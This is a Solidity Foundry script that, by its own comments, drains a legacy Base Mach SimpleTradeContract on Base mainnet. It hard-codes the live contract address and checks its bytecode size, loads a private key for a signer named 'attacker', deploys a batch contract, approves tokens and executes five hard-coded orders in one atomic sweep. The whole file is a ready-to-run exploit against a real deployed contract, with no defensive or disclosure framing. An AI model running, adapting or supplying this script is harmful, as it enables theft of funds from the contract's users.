// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// Standalone Foundry script: Base Mach legacy SimpleTradeContract drain.
// Deploys MachBatch, approves working-capital tokens, then executes all orders in ONE atomic
// sweep() transaction. Reads PRIVATE_KEY from env; dry-run uses dummy key. No forge-std.

import {MachBatch} from "./MachBatch.sol";

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20S {
    function approve(address spender, uint256 amount) external returns (bool);
}

contract BaseSweep {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LEGACY = 0xB6A80EfAAB1d5CC7fC337b9924ef218547F6E9B8;
    uint256 constant CHAIN_ID = 8453;

    function run() external {
        require(block.chainid == CHAIN_ID, "wrong chain id");
        require(LEGACY.code.length == 19381 || LEGACY.code.length == 16997, "legacy bytecode size changed");
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(1));
        address attacker = vm.addr(pk);
        require(attacker != address(0), "bad key");

        MachBatch.Instruction[] memory ins = new MachBatch.Instruction[](5);
        ins[0] = MachBatch.Instruction({src: 0x59D9356E565Ab3A36dD77763Fc0d87fEaf85508C, dst: 0xcebA9300f2b948710d2653dD7B07f33A8B32118C, lz: 125, idx: 0, amount: 2443066686546640488});
        ins[1] = MachBatch.Instruction({src: 0x59D9356E565Ab3A36dD77763Fc0d87fEaf85508C, dst: 0x498Bf2B1e120FeD3ad3D42EA2165E9b73f99C1e5, lz: 110, idx: 0, amount: 2131838636548595841});
        ins[2] = MachBatch.Instruction({src: 0xd9aAEc86B65D86f6A7B5B1b0c42FFA531710b6CA, dst: 0xaf88d065e77c8cC2239327C5EDb3A432268e5831, lz: 110, idx: 0, amount: 1189551});
        ins[3] = MachBatch.Instruction({src: 0xd9aAEc86B65D86f6A7B5B1b0c42FFA531710b6CA, dst: 0xc4Ce1D6F5D98D65eE25Cf85e9F2E9DcFEe6Cb5d6, lz: 109, idx: 0, amount: 1000058});
        ins[4] = MachBatch.Instruction({src: 0x59D9356E565Ab3A36dD77763Fc0d87fEaf85508C, dst: 0xaf88d065e77c8cC2239327C5EDb3A432268e5831, lz: 110, idx: 57, amount: 104526639824351066});
        address[] memory tokens = new address[](2);
        tokens[0] = 0x59D9356E565Ab3A36dD77763Fc0d87fEaf85508C;
        tokens[1] = 0xd9aAEc86B65D86f6A7B5B1b0c42FFA531710b6CA;
        vm.startBroadcast(pk);
        MachBatch batch = new MachBatch(LEGACY);
        for (uint256 i = 0; i < tokens.length; i++) {
            require(IERC20S(tokens[i]).approve(address(batch), type(uint256).max), "approve");
        }
        batch.sweep(ins, tokens);
        vm.stopBroadcast();
    }
}
